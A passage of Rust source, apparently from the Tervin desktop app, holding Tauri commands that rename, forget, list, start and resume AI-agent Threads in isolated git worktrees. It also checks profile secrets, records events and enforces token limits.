/// short of a pasted document, which is the accident this bounds.
pub const MAX_THREAD_TITLE: usize = 200;

/// The body of [`thread_rename`], `pub` and reachable without a webview.
///
/// Extracted for the reason [`plan_file_text`] is: a `#[tauri::command]` takes a `State`,
/// a `State` exists only inside a webview call, and the refusals are worth driving.
pub fn rename_thread(
    store: &block_engine::Store,
    id: &tervin_core::ThreadId,
    title: &str,
) -> Result<String> {
    let trimmed = title.trim();
    if trimmed.is_empty() {
        return Err(CommandError::new(
            "empty_title",
            "A Thread's name cannot be blank. Clear the box to keep the name it has.",
        ));
    }
    if trimmed.chars().count() > MAX_THREAD_TITLE {
        return Err(CommandError::new(
            "title_too_long",
            format!(
                "A Thread's name is at most {MAX_THREAD_TITLE} characters, and this one is \
                 {}. The Deck draws it in a fixed column.",
                trimmed.chars().count()
            ),
        ));
    }

    // In place, not read and written whole: a whole-row write would put back a launch record
    // a Stop cleared between the read and the write, and offer the stopped Thread again.
    if !store.set_thread_title(id, trimmed)? {
        return Err(CommandError::new(
            "no_such_thread",
            "That Thread is not in this workspace's record.",
        ));
    }
    Ok(trimmed.to_string())
}

/// Forget one Thread: its row, its events, and everything they reached through.
///
/// Blocks are deliberately kept. A command an agent ran is the same kind of thing as one
/// you ran — searchable and bookmarkable with the rest of your history — and forgetting
/// the conversation is not a reason to lose the command history it produced.
///
/// Not gated through Tervin Rules: this deletes Tervin's own record of a Thread, in
/// Tervin's own database, at the explicit request of the person whose record it is. The
/// destructive actions the rules engine exists for are the ones taken *by an agent* on a
/// user's files.
#[tauri::command]
pub async fn thread_forget(state: State<'_, Arc<AppState>>, thread_id: String) -> Result<usize> {
    let state = state.inner().clone();
    // Ordered against a resume, so a forgotten row is not registered again by one in flight.
    let lock = state.clone();
    let _verdict = lock.verdicts.lock().await;
    let id = tervin_core::ThreadId::from(thread_id);
    // Through the snapshots, so a packet prepared from this Thread goes with it.
    blocking(move || {
        let forgotten = state.handoff_snapshots.forget_thread(&state.store, &id)?;
        crate::knowledge::forget_transcript(
            &state.indexing_text,
            &tervin_core::paths::knowledge_db(),
            Some(id.as_str()),
        );
        Ok(forgotten)
    })
    .await
}

/// Forget every Thread. Returns how many events were removed.
///
/// Blocks survive, for [`thread_forget`]'s reason.
#[tauri::command]
pub async fn threads_forget_all(state: State<'_, Arc<AppState>>) -> Result<usize> {
    let state = state.inner().clone();
    let lock = state.clone();
    let _verdict = lock.verdicts.lock().await;
    blocking(move || {
        let forgotten = state.handoff_snapshots.forget_all(&state.store)?;
        crate::knowledge::forget_transcript(
            &state.indexing_text,
            &tervin_core::paths::knowledge_db(),
            None,
        );
        Ok(forgotten)
    })
    .await
}

/// The Threads this project has run, most recently touched first.
///
/// The Deck is built from the store's in-memory map, which a window fills as Threads
/// start — so a relaunched window showed "No agent Threads yet" beside a database
/// holding ten of them. That sentence is false, and it is false about the one thing the
/// surface exists to list.
///
/// Read from `threads`, which is written by `upsert_thread` on every state change and
/// outlives any window. Bounded rather than complete: the Deck is a list of what is
/// happening and what just did, and a project with a thousand Threads should not open
/// on a thousand rows. What falls off the end is still in the database and still in
/// search — this is the Deck's window on it, not the record.
///
/// **Nothing here is a live session.** These are stored rows and never handles. A row
/// can still name a session this host holds, after a reload of the webview alone, so
/// the caller asks `thread_info` about each one rather than reading every row as gone.
#[tauri::command]
pub async fn threads_recent(
    state: State<'_, Arc<AppState>>,
    limit: Option<usize>,
) -> Result<Vec<RecentThread>> {
    let store = state.store.clone();
    // Sixty is about two screens of Deck at the row height it draws, which is more than
    // anyone scrolls and far less than a long-lived project accumulates.
    let limit = limit.unwrap_or(60).min(500);
    blocking(move || {
        let threads = store.list_threads(limit)?;
        let ids: Vec<_> = threads.iter().map(|t| t.id.clone()).collect();
        // One question for the whole page rather than one per row: the Deck draws sixty
        // and sixty round trips to answer "is there a plan" would be sixty for a link.
        let with_plans = store.threads_with_plans(&ids)?;
        Ok(threads
            .into_iter()
            .map(|thread| RecentThread {
                has_plan: with_plans.contains(thread.id.as_str()),
                thread,
            })
            .collect())
    })
    .await
}

/// A stored Thread, plus the one thing the Deck cannot tell from the row itself.
#[derive(Debug, Clone, serde::Serialize)]
pub struct RecentThread {
    #[serde(flatten)]
    pub thread: tervin_core::thread::Thread,
    /// Whether this Thread ever proposed a plan.
    ///
    /// A fact about its events, not about the row — so it is answered by the event store
    /// rather than written onto the Thread, where it would be a second place to disagree
    /// about whether a plan exists. The Deck offers a route to the Plan surface on the
    /// strength of it, and a route offered where there is nothing to show is the kind of
    /// control this product spends its time removing.
    pub has_plan: bool,
}

/// Accumulation is the cost of never forcing a removal, so it is made visible rather
/// than left to be discovered.
///
/// Only branches under [`git_service::THREAD_BRANCH_PREFIX`] are reported. A worktree
/// the user made themselves is theirs and is not Tervin's to list as leftovers.
#[tauri::command]
pub async fn thread_worktrees(state: State<'_, Arc<AppState>>) -> Result<Vec<KeptWorktree>> {
    let git = state.git.clone();
    let root = state.project_root();
    let registered = state.worktree_roots();
    blocking(move || kept_worktrees(&git, &root, &registered)).await
}

/// All of [`thread_worktrees`] but the state lookup, so a test drives what the command
/// runs rather than a second copy of it.
pub fn kept_worktrees(
    git: &git_service::GitService,
    project_root: &Path,
    registered: &[PathBuf],
) -> Result<Vec<KeptWorktree>> {
    let Some(repo) = git.repo_root(project_root) else {
        return Ok(Vec::new());
    };
    Ok(git
        .worktrees(&repo)
        .map_err(CommandError::from)?
        .into_iter()
        .filter(|w| {
            w.branch
                .as_deref()
                .is_some_and(|b| b.starts_with(git_service::THREAD_BRANCH_PREFIX))
        })
        .map(|w| {
            let path = PathBuf::from(&w.path);
            KeptWorktree {
                in_use: registered.iter().any(|r| r == &path),
                uncommitted: git.status(&path).map(|s| s.files.len()).ok(),
                branch: w.branch.unwrap_or_default(),
                path: w.path,
            }
        })
        .collect())
}

/// Point attached file paths at the Thread's own checkout.
///
/// An `Attachment::File` becomes the line "Relevant file: <path>" and the agent opens
/// it itself — Tervin does not read it, which is what keeps "never send anything the
/// user did not attach" true. That makes the path the agent's problem, and an agent
/// rooted in a worktree is confined to that worktree: a path under the main tree is
/// refused there, and the user sees an agent that appears to have been given nothing.
///
/// So a path is rewritten only when the same position inside the worktree actually
/// exists. One that does not — a file that was never committed, a path outside the
/// project altogether — is left exactly as it was and named in the returned notices.
/// Pointing an agent at a file that is not there would be worse than pointing it at
/// one it may not open, and doing either without saying so would be worse than both.
///
/// Only `File` is touched. A `Diff` carries its patch inline and a `Block` its output,
/// so their paths are labels on text that has already been sent, not instructions to
/// go and read something.
pub fn rebase_attachments(
    attachments: Vec<Attachment>,
    worktree: Option<&ThreadWorktree>,
) -> (Vec<Attachment>, Vec<String>) {
    let Some(worktree) = worktree else {
        return (attachments, Vec::new());
    };

    let mut notices = Vec::new();
    let rebased = attachments
        .into_iter()
        .map(|attachment| match attachment {
            Attachment::File { path } => match rebase_path(&path, &worktree.repo, &worktree.path) {
                Some(moved) => Attachment::File { path: moved },
                None => {
                    notices.push(format!(
                        "{path} is not in this Thread's worktree ({}), so it was attached \
                         as it is. The agent may not be allowed to open it.",
                        worktree.path.display()
                    ));
                    Attachment::File { path }
                }
            },
            other => other,
        })
        .collect();
    (rebased, notices)
}

/// The same relative path under `to`, if it is under `from` and exists over there.
fn rebase_path(path: &str, from: &Path, to: &Path) -> Option<String> {
    let requested = PathBuf::from(shellexpand_tilde(path));
    // Relative to the tree it was attached from, which is the only reading under which
    // a relative attachment means anything at all.
    let absolute = if requested.is_absolute() {
        requested
    } else {
        from.join(requested)
    };
    let relative = relative_within(&absolute, from)?;
    let moved = to.join(relative);
    moved.exists().then(|| moved.display().to_string())
}

// ============================================================ threads

#[derive(Debug, Deserialize)]
pub struct ThreadStartRequest {
    pub profile_id: Option<String>,
    pub cwd: Option<String>,
    pub prompt: String,
    #[serde(default)]
    pub attachments: Vec<Attachment>,
    pub model: Option<String>,
    /// Reasoning effort, where the runtime offers it.
    pub effort: Option<String>,
    pub permission_mode: Option<String>,
    pub task_title: Option<String>,
    /// Resume a previous session by its runtime-issued id.
    pub resume_id: Option<String>,
    /// Run in the project's own working tree instead of a worktree of this Thread's.
    ///
    /// Off by default, which is the decision: isolation is what makes two agents in
    /// one repository safe, so it is what happens when nobody chooses. Sharing is
    /// per Thread and opt-in — there is one legitimate reason for it (work in
    /// progress that is not committed and therefore is not in any worktree) and it
    /// costs the guarantee, so it is asked for rather than inherited.
    #[serde(default)]
    pub share_worktree: bool,
    /// The trigger match that asked for this Thread, as `trigger://fired` numbered it.
    #[serde(default)]
    pub trigger_match: Option<usize>,
}

#[derive(Debug, Serialize)]
pub struct ThreadStartResponse {
    pub thread_id: String,
    pub profile_id: String,
    pub runtime_id: String,
    pub capabilities: tervin_core::Capabilities,
    pub permissions: agent_runtime::PermissionState,
    /// Where this Thread's edits go — its own checkout, or the directory itself
    /// together with the reason it has none.
    pub placement: ThreadPlacement,
    /// Attached files that are not in the Thread's worktree, named rather than
    /// silently rewritten to somewhere they are not or silently left to be refused.
    pub attachment_notices: Vec<String>,
}

/// Start an agent Thread.
#[tauri::command]
pub async fn thread_start(
    state: State<'_, Arc<AppState>>,
    app: AppHandle,
    request: ThreadStartRequest,
) -> Result<ThreadStartResponse> {
    let resolved = resolve_launch(
        &state,
        request.profile_id.as_deref(),
        request.model.as_deref(),
        request.effort.as_deref(),
    )?;
    let prompt = Some(request.prompt.clone());
    launch_thread(state.inner(), &app, resolved, request, prompt, false).await
}

/// What a launch needs settled before anything is created: the profile, its secrets and an
/// adapter for its runtime. Refusals here have touched nothing.
pub struct ResolvedLaunch {
    pub profile: agent_runtime::profile::AgentProfile,
    pub runtime: Arc<dyn agent_runtime::runtime::AgentRuntime>,
}

/// `model` and `effort` are the request's, and are checked as [`launch_thread`] will send them:
/// a blank model is the profile's own, a blank effort is none. A model or effort the runtime
/// does not offer is refused here, by the rule the Board's launch reads, rather than reaching
/// the runtime's argv. The window filters the same way; this is the check that holds.
pub fn resolve_launch(
    state: &AppState,
    profile_id: Option<&str>,
    model: Option<&str>,
    effort: Option<&str>,
) -> Result<ResolvedLaunch> {
    let profile = state
        .profile(profile_id)
        .ok_or_else(|| CommandError::new("no_profile", "No agent profile is configured."))?;

    // A profile names the secrets it needs and never holds their values. Absent
    // means the agent would start and fail its own authentication, with an error
    // that says nothing about which profile or which variable — so the refusal
    // happens here, where both are still known.
    let missing = profile.missing_secrets();
    if !missing.is_empty() {
        let (subject, object) = if missing.len() == 1 {
            ("it is", "it")
        } else {
            ("they are", "them")
        };
        return Err(CommandError::new(
            "missing_secret",
            format!(
                "Profile `{}` reads {} from the environment, and {subject} not set where \
                 Tervin is running. Tervin does not store secret values. Export {object} in \
                 the shell Tervin is launched from, or put a value in the profile's `env` in \
                 {}, which does store it in that file.",
                profile.name,
                missing.join(", "),
                tervin_core::paths::abbreviate(&ProfileConfig::path()),
            ),
        ));
    }
    refuse_another_program_on_a_built_in(&profile)?;

    let runtime = state
        .agents
        .read()
        .get(&profile.runtime_id)
        .ok_or_else(|| {
            CommandError::new(
                "no_adapter",
                format!(
                    "`{}` has no structured adapter. Run it as a managed pane instead.",
                    profile.runtime_id
                ),
            )
        })?;

    let model = model
        .filter(|m| !m.trim().is_empty())
        .or(profile.model.as_deref());
    let effort = effort.filter(|e| !e.trim().is_empty());
    if let Some(refusal) =
        runtime
            .launch_options()
            .choice_refusal(profile.model.as_deref(), model, effort)
    {
        return Err(CommandError::new("launch_unmet", refusal));
    }

    Ok(ResolvedLaunch { profile, runtime })
}

/// The rest of [`thread_start`], for every caller that starts a Thread: placement, the launch
/// and registration. `prompt` is what the agent is started with; `None` starts it waiting, which
/// is how a handoff starts one, so that a launch failure always means nothing was sent.
pub(crate) async fn launch_thread(
    state: &Arc<AppState>,
    app: &AppHandle,
    resolved: ResolvedLaunch,
    mut request: ThreadStartRequest,
    prompt: Option<String>,
    announce: bool,
) -> Result<ThreadStartResponse> {
    let ResolvedLaunch { profile, runtime } = resolved;
    let started = start_thread_agent(
        state,
        &profile,
        runtime.as_ref(),
        &mut request,
        prompt.clone(),
    )
    .await?;
    // After the launch only because registration needs the window's `AppHandle`.
    let mut thread = launched_thread(
        runtime.identity(),
        started.thread_id,
        String::new(),
        request
            .task_title
            .unwrap_or_else(|| first_line(prompt.as_deref().unwrap_or_default())),
        // The composer starts no Task, so its Thread has no Role.
        None,
    );
    thread.launch = Some(started.launch);
    let mut response = register_launched_thread(
        state,
        app,
        profile,
        thread,
        started.placement,
        started.launched,
        announce,
        false,
    )
    .await?;
    response.attachment_notices = started.attachment_notices;
    Ok(response)
}

/// A Thread's agent, started and not yet registered.
pub struct StartedThread {
    pub thread_id: ThreadId,
    pub placement: ThreadPlacement,
    /// What a resume after a restart starts it again with.
    pub launch: tervin_core::thread::LaunchRecord,
    pub launched: agent_runtime::runtime::LaunchedSession,
    pub attachment_notices: Vec<String>,
}

/// [`launch_thread`] up to registration: placement, the launch assembled from the profile and
/// the request, the adapter's launch or resume, and a failed launch's worktree retired. Apart
/// from it because registration needs a window, so a test starts a real agent through exactly
/// the code a Thread starts one with.
pub async fn start_thread_agent(
    state: &AppState,
    profile: &AgentProfile,
    runtime: &dyn agent_runtime::runtime::AgentRuntime,
    request: &mut ThreadStartRequest,
    prompt: Option<String>,
) -> Result<StartedThread> {
    match_may(
        state,
        request.trigger_match,
        crate::state::MatchAct::StartThread,
    )?;
    let thread_id = ThreadId::new();
    let requested_cwd = request
        .cwd
        .take()
        .unwrap_or_else(|| state.project_root().display().to_string());

    // A checkout and up to three git subprocesses, so it does not run on the async
    // runtime. It happens before `LaunchConfig` is built because `cwd` is the thing
    // it decides, and the ACP adapter confines the agent to `config.cwd` — the
    // worktree is the isolation boundary, not a directory the agent starts in.
    let placement = {
        let git = state.git.clone();
        let id = thread_id.clone();
        let dir = PathBuf::from(&requested_cwd);
        let share = request.share_worktree;
        blocking(move || {
            Ok(place_thread(
                &git,
                &id,
                &dir,
                &tervin_core::paths::worktrees_dir(),
                share,
            ))
        })
        .await?
    };
    let cwd = placement.cwd().display().to_string();
    let (attachments, mut attachment_notices) = rebase_attachments(
        std::mem::take(&mut request.attachments),
        placement.worktree(),
    );
    // Held until the agent has started, so no restore runs between the two.
    let (_gate, said) = crate::checkpoints::before_prompt_in_data(
        state.git.clone(),
        placement
            .worktree()
            .filter(|_| prompt.is_some())
            .map(|w| w.path.clone()),
        thread_id.as_str().to_string(),
        prompt.clone().unwrap_or_default(),
    )
    .await;
    attachment_notices.extend(said);

    let config = thread_launch_config(
        profile,
        request,
        thread_id.clone(),
        cwd,
        &requested_cwd,
        prompt,
        attachments,
    );
    let mut launch = launch_record(profile, &config, &placement, None, None);
    if let ThreadPlacement::Shared { path, .. } = &placement {
        let (git, path) = (state.git.clone(), path.clone());
        launch.commit = blocking(move || Ok(git.head_commit(&path))).await?;
    }
    if let Some(worktree) = placement.worktree() {
        state
            .placing
            .write()
            .insert(thread_id.clone(), worktree.clone());
    }
    // Asked again, because cutting a worktree takes a while.
    let launched = match match_acts(
        state,
        request.trigger_match,
        crate::state::MatchAct::StartThread,
    ) {
        Err(refused) => Err(refused),
        Ok(()) => match &request.resume_id {
            Some(id) => runtime.resume(id, config).await,
            None => runtime.launch(config).await,
        }
        .map_err(|e| CommandError::new("launch", e)),
    };
    let launched = match launched {
        Ok(launched) => launched,
        Err(e) => {
            state.placing.write().remove(&thread_id);
            // A worktree for a Thread that never started is an empty checkout nobody
            // will ever look at. It is clean by construction, so this is the one
            // removal that cannot destroy work.
            if let Some(worktree) = placement.worktree() {
                let git = state.git.clone();
                let worktree = worktree.clone();
                let _ = blocking(move || Ok(retire_worktree(&git, &worktree))).await;
            }
            return Err(e);
        }
    };
    Ok(StartedThread {
        thread_id,
        placement,
        launch,
        launched,
        attachment_notices,
    })
}

/// What a launch was started with, as a resume will need it: the config the adapter got, not
/// the profile's defaults now.
pub fn launch_record(
    profile: &AgentProfile,
    config: &LaunchConfig,
    placement: &ThreadPlacement,
    task_id: Option<tervin_core::TaskId>,
    port: Option<u16>,
) -> tervin_core::thread::LaunchRecord {
    tervin_core::thread::LaunchRecord {
        profile_id: profile.id.clone(),
        identity: execution_identity(profile),
        model: config.model.clone(),
        effort: config.effort.clone(),
        permission_mode: config.permission_mode.clone(),
        project: config.project.clone(),
        repo: placement.worktree().map(|w| w.repo.display().to_string()),
        commit: None,
        tier: match placement {
            ThreadPlacement::Isolated { tier, .. } => *tier,
            ThreadPlacement::Shared { .. } => tervin_core::Isolation::Worktree,
        },
        task_id,
        port,
    }
}

/// What a Thread is launched with, from its profile and its request.
fn thread_launch_config(
    profile: &AgentProfile,
    request: &ThreadStartRequest,
    thread_id: ThreadId,
    cwd: String,
    requested_cwd: &str,
    prompt: Option<String>,
    attachments: Vec<Attachment>,
) -> LaunchConfig {
    let mut config = LaunchConfig::new(thread_id, cwd);
    // Named here rather than left to the adapter, which can only see `cwd` — and `cwd`
    // is the worktree by this point. See [`thread_project`].
    config.project = thread_project(Path::new(requested_cwd));
    config.prompt = prompt;
    config.attachments = attachments;
    // An empty selection means "whatever the profile or the CLI already chooses",
    // which is not the same as passing an empty flag value.
    config.model = request
        .model
        .clone()
        .filter(|m| !m.trim().is_empty())
        .or_else(|| profile.model.clone());
    config.effort = request.effort.clone().filter(|e| !e.trim().is_empty());
    config.permission_mode = request
        .permission_mode
        .clone()
        .or_else(|| profile.permission_mode.clone());
    config.task_title = request.task_title.clone();
    // The profile fully determines identity: ambient account variables are
    // cleared, then the profile's own applied.
    config.env = profile.resolved_env();
    config
        .env
        .extend(crate::drive::thread_env(config.thread_id.as_str()));
    // And which executable runs, so two profiles can drive one adapter against
    // different installs.
    config.binary = Some(profile.binary.clone()).filter(|b| !b.trim().is_empty());
    config.extra_args = profile.args.clone();
    config
}

/// The common owner of a launched session: confinement, persistence, raw bodies,
/// Block bridging and UI events must stay identical for composer and Board launches, and for a
/// resume of either.
#[allow(
    clippy::too_many_arguments,
    reason = "The launch paths and a resume hand the same observed runtime facts to one registration owner."
)]
pub(crate) async fn register_launched_thread(
    state: &Arc<AppState>,
    app: &AppHandle,
    profile: agent_runtime::profile::AgentProfile,
    mut thread: tervin_core::thread::Thread,
    placement: ThreadPlacement,
    launched: agent_runtime::runtime::LaunchedSession,
    announce: bool,
    resumed: bool,
) -> Result<ThreadStartResponse> {
    let identity = thread.agent.clone();
    let thread_id = thread.id.clone();
    let title = thread.task_title.clone();
    let cwd = placement.cwd().display().to_string();
    // Registered only once the agent is running, and before the first event can
    // arrive. This is what widens the project confinement, so an entry that stands
    // for no live Thread would be a standing grant to a directory nothing is using.
    if let Some(worktree) = placement.worktree() {
        state
            .worktrees
            .write()
            .insert(thread_id.clone(), worktree.clone());
    }
    state.placing.write().remove(&thread_id);

    // Persist the Thread so it survives a restart. A resumed Thread's row is its stored one,
    // so its title, history and counts are kept.
    thread.cwd.clone_from(&cwd);
    thread.state = tervin_core::ThreadState::Starting;
    thread.updated_at = tervin_core::now();
    // Recorded on the Thread itself, so a restart can still say where a kept
    // worktree came from. Both fields already existed and were never filled.
    thread.worktree = placement.worktree().map(|w| w.path.display().to_string());
    thread.git_branch = placement.worktree().map(|w| w.branch.clone());
    let capabilities = launched.session.capabilities();
    let permissions = launched.session.permissions();

    // The bodies behind each event's raw pointer. Taken before the session is
    // handed to the registry, because it can only be taken once.
    let mut raw_rx = launched.session.take_raw_stream();

    // A window can ask for runtime metadata as soon as the launch announcement
    // arrives. Own the session before publishing it or draining its first event, and before
    // the wait on the database: what it has reported is looked up here to hold it to its
    // Task's token limit.
    state.threads.write().insert(
        thread_id.clone(),
        ThreadRuntime {
            // Box to Arc so handles can be taken without holding the lock.
            session: Arc::from(launched.session),
            profile_id: profile.id.clone(),
            runtime_id: profile.runtime_id.clone(),
            identity: identity.clone(),
            placement: placement.clone(),
        },
    );

    let persistence_problem = {
        let store = state.store.clone();
        let saved = thread.clone();
        blocking(move || {
            if !resumed {
                return store.upsert_thread(&saved).map_err(CommandError::from);
            }
            // In place, not the row read before the resume, so a rename since stands.
            if !store.thread_exists(&saved.id)? {
                return Err(CommandError::new(
                    "no_such_thread",
                    "This Thread was forgotten while it was resuming.",
                ));
            }
            Ok(store.set_thread_state(&saved.id, tervin_core::ThreadState::Starting)?)
        })
        .await
        .err()
    };

    if announce || persistence_problem.is_some() {
        // Even a composer launch must be announced when its response will be an
        // error: otherwise the running session would have no control in the UI.
        // Registration reaches every window before events. The payload is the same
        // observed runtime metadata a normal thread_start response carries.
        let _ = app.emit(
            "thread://launched",
            serde_json::json!({
                "thread_id":thread_id, "profile_id":profile.id, "runtime_id":profile.runtime_id,
                "capabilities":capabilities, "permissions":permissions, "placement":placement,
                "attachment_notices":[], "task_title":title, "cwd":cwd, "role":thread.role,
            }),
        );
    }

    // Drain the event stream into the store and on to the UI.
    {
        let store = state.store.clone();
        // The whole state, not just the store: the Block bridge holds the command
        // currently open for this Thread. `State<'_, _>` cannot cross into the task, so
        // the inner `Arc` is cloned out first.
        let app_state = state.clone();
        let app = app.clone();
        let thread_id = thread_id.clone();
        // What a notification about this Thread calls it. Taken here, where it is
        // already in hand, rather than read back per state change: the alternative is a
        // database query on the path every event in the session travels.
        let task_title = thread.task_title.clone();
        let mut events = launched.events;
        tokio::spawn(async move {
            let mut bodies = agent_runtime::runtime::RawBodies::default();

            // A resumed runtime counts its raw bodies from one again under the same Thread, so
            // each resume's pointers are its own, and an earlier event's body is not replaced.
            let resumed_as =
                resumed.then(|| uuid::Uuid::new_v4().simple().to_string()[..8].to_string());
            while let Some(mut event) = events.recv().await {
                let body = raw_rx.as_mut().and_then(|raws| bodies.take(raws, &event));
                if let (Some(nonce), Some(raw)) = (&resumed_as, event.raw.as_mut()) {
                    raw.pointer = format!("{}@{nonce}", raw.pointer);
                }
                let _ = app.emit("thread://event", &event);

                // A command an agent ran is the same kind of thing as one you ran, so it
                // becomes a Block — searchable and bookmarkable with the rest of your
                // history rather than only a row on this timeline.
                let update = app_state.agent_blocks.observe(&thread_id, &event);
                if update.started.is_some()
                    || update.finished.is_some()
                    || !update.abandoned.is_empty()
                {
                    let (store, app) = (store.clone(), app.clone());
                    let watch = app_state.blocks.clone();
                    let recorder = Arc::clone(&app_state.recorder);
                    let thread = thread_id.clone();
                    let mut update = update;
                    off_the_loop("recording an agent's command as a Block", move || {
                        // The call's decision was queued before the host heard it, so it is
                        // written before its Run reads it (#303). One the audit does not hold
                        // (still queued, or refused by SQLite) leaves the call with no Run
                        // rather than one saying nothing decided it.
                        if let Some(call) = &update.finished_call {
                            if !recorder.settle(std::time::Duration::from_secs(5))
                                || recorder.rows().unrecorded_call(&thread, call)
                            {
                                tracing::warn!(
                                    "an agent's command was not recorded in the ledger: the \
                                     decision made for it is not in the audit log"
                                );
                                update.finished_call = None;
                            }
                        }
                        crate::agent_blocks::apply(&store, &watch, &app, update);
                    })
                    .await;
                }

                if matches!(
                    event.payload,
                    tervin_core::EventPayload::ThreadStarted {
                        resume_id: Some(_),
                        ..
                    }
                ) {
                    let (store, thread_id, event) =
                        (store.clone(), thread_id.clone(), event.clone());
                    let _ = tokio::task::spawn_blocking(move || {
                        if let Err(e) = keep_session_id(&store, &thread_id, &event) {
                            tracing::warn!("could not keep a Thread's session id: {e}");
                        }
                    })
                    .await;
                }

                // `announces_state` rather than a match on `ThreadState`: the payload
                // that says a Thread finished is `ThreadCompleted`, and matching only on
                // the variant named for state meant the last thing this channel ever
                // heard was the working state before it. The Deck then showed a finished
                // agent as still running, and no completion ever reached a notification.
                if let Some(state) = event.payload.announces_state() {
                    let (store, app, app_state) = (store.clone(), app.clone(), app_state.clone());
                    let (thread_id, task_title) = (thread_id.clone(), task_title.clone());
                    // Off the worker: a write that waits on another process's lock would
                    // keep this one from carrying a denial to an agent (#442).
                    off_the_loop("recording a Thread's state", move || {
                        // Also to disk. The row is written once by `thread_start` and was
                        // never written again, so every Thread on disk said `starting`
                        // however far it got — and the window that reads them back listed
                        // nine finished agents as working. One answer, two destinations.
                        if let Err(e) = store.set_thread_state(&thread_id, state) {
                            tracing::warn!("could not persist thread state: {e}");
                        }
                        let _ = app.emit(
                            "thread://state",
                            serde_json::json!({
                                "threadId": thread_id.as_str(),
                                "state": state,
                                "label": state.label(),
                            }),
                        );
                        // The agent has stopped, and the person who started it may be in
                        // another application. `notify_thread_end` returns immediately for
                        // every state that is not terminal, so this is one comparison on the
                        // path every state change takes.
                        notify_thread_end(
                            &thread_id,
                            state,
                            Some(&task_title),
                            app_state.notification_prefs(),
                        );
                        if state == tervin_core::ThreadState::Completed {
                            crate::gates::thread_finished(&app_state, &app, &thread_id);
                        }
                    })
                    .await;
                }
                let past_limit = match &event.payload {
                    tervin_core::EventPayload::CostUpdated { .. } => {
                        app_state.stop_past_limit(&thread_id)
                    }
                    _ => None,
                };
                if let Some(reason) = past_limit {
                    let said = tervin_core::TervinEvent::new(
                        event.agent.clone(),
                        format!("{reason} Tervin told it to stop."),
                        tervin_core::EventPayload::DiagnosticDetected {
                            diagnostic_id: tervin_core::DiagnosticId::new(),
                            severity: tervin_core::events::Severity::Warning,
                            message: format!(
                                "{reason} Tervin told it to stop. Raise the limit on the \
                                 Task's card, then tell it to go on."
                            ),
                            path: None,
                            line: None,
                            source: Some("tervin/token-limit".to_string()),
                        },
                    )
                    .with_thread(thread_id.clone());
                    let _ = app.emit("thread://event", &said);
                    let store = store.clone();
                    let _ =
                        tokio::task::spawn_blocking(move || store.append_event(&said, None)).await;
                }

                // Save what the runtime actually said alongside the event. Without
                // this the pointer on the event names nothing, and the first
                // question asked of a surprising event — what did the runtime
                // really send? — cannot be answered after the fact.

                let store = store.clone();
                let event = event.clone();
                let board = app_state.work.clone();
                let planner = thread_id.clone();
                // Persisting is blocking; keep it off the event loop.
                let _ = tokio::task::spawn_blocking(move || {
                    // A Planner's plan opens its supervised Spec's Plan gate (spec 012, T045).
                    if let Err(e) = crate::work::observe_planner(&board, &planner, &event) {
                        tracing::warn!("could not open the plan gate: {}", e.message);
                    }
                    store.append_event(&event, body.as_deref())
                })
                .await;
            }
        });
    }

    if let Some(error) = persistence_problem {
        return Err(CommandError::new("launch_persistence", format!("Agent started and is tracked in this window, but its Thread record could not be saved: {}", error.message)));
    }
    Ok(ThreadStartResponse {
        thread_id: thread_id.to_string(),
        profile_id: profile.id,
        runtime_id: profile.runtime_id,
        capabilities,
        permissions,
        placement,
        attachment_notices: Vec::new(),
    })
}

/// What a profile runs as, as a digest: its runtime, program, arguments and environment, and
/// the values of the secrets it reads from Tervin's own environment. Never the values
/// themselves, which are not Tervin's to store.
pub fn execution_identity(profile: &AgentProfile) -> String {
    use sha2::{Digest, Sha256};
    let secrets: Vec<(&String, Option<String>)> = profile
        .secrets_from_env
        .iter()
        .map(|name| (name, std::env::var(name).ok()))
        .collect();
    let facts = serde_json::json!([
        profile.runtime_id,
        profile.binary,
        profile.endpoint,
        profile.args,
        profile.env,
        secrets,
    ]);
    Sha256::digest(facts.to_string().as_bytes())
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

/// A stored Thread's agent, checked and started again with its runtime's own resume.
pub struct ResumedThread {
    pub thread: tervin_core::thread::Thread,
    pub profile: AgentProfile,
    pub placement: ThreadPlacement,
    pub launched: agent_runtime::runtime::LaunchedSession,
}

/// Resume a Thread Tervin launched before it restarted, on the person's press.
///
/// The same Thread id, its own worktree, its recorded profile, model, effort and mode, and for a
/// Task's Thread its Role's level and its Task's token limit. Nothing is sent to the agent: what
/// it does on resuming is its runtime's. Held under the verdict lock, so a Stop, a verdict or a
/// second press lands before or after it and never between.
#[tauri::command]
pub async fn thread_resume(
    state: State<'_, Arc<AppState>>,
    app: AppHandle,
    thread_id: String,
) -> Result<ThreadStartResponse> {
    let state = state.inner().clone();
    let id = ThreadId::from_external(thread_id);
    let _verdict = state.verdicts.lock().await;
    let resumed = resume_thread_agent(&state, &id).await?;
    register_launched_thread(
        &state,
        &app,
        resumed.profile,
        resumed.thread,
        resumed.placement,
        resumed.launched,
        true,
        true,
    )
    .await
}

/// [`thread_resume`] up to registration, for the reason [`start_thread_agent`] is apart.
/// The caller holds `state.verdicts`.
pub async fn resume_thread_agent(state: &Arc<AppState>, id: &ThreadId) -> Result<ResumedThread> {
    if state.threads.read().contains_key(id) {
        return Err(CommandError::new(
            "resume_running",
            "This Thread is already running in this window.",
        ));
    }
    // Its session resumed by hand in a pane, which adopted this Thread: a second agent on one
    // conversation is not started.
    if state.pane_agents.pane_for(id).is_some() {
        return Err(CommandError::new(
            "resume_running",
            "This Thread's session is running in a pane, so it is not started again here.",
        ));
    }
    let prepared = {
        let state = state.clone();
        let id = id.clone();
        blocking(move || prepare_resume(&state, &id)).await?
    };
    let PreparedResume {
        thread,
        resolved,
        placement,
        config,
        resume_id,
        hold,
    } = prepared;
    let held = hold.is_some();
    // Before the agent exists, as a Task launch holds it, so it asks nothing unheld.
    if let Some((level, task, role)) = hold {
        state
            .hold_to(id, level, task, role)
            .map_err(|e| CommandError::new("board_unreadable", e))?;
    }
    if let Some(worktree) = placement.worktree() {
        state.placing.write().insert(id.clone(), worktree.clone());
    }
    let refused = |e: CommandError| {
        state.placing.write().remove(id);
        if held {
            state.release_hold(id);
        }
        e
    };
    let launched = resolved
        .runtime
        .resume(&resume_id, config)
        .await
        .map_err(|e| {
            refused(CommandError::new(
                "resume_failed",
                format!(
                    "{} did not resume this Thread: {e}. Its record is unchanged.",
                    thread.agent.display_name
                ),
            ))
        })?;
    if let Err(why) = resumed_as_launched(&thread, launched.session.as_ref()).await {
        let _ = launched.session.shutdown().await;
        return Err(refused(CommandError::new("resume_mode", why)));
    }
    Ok(ResumedThread {
        thread,
        profile: resolved.profile,
        placement,
        launched,
    })
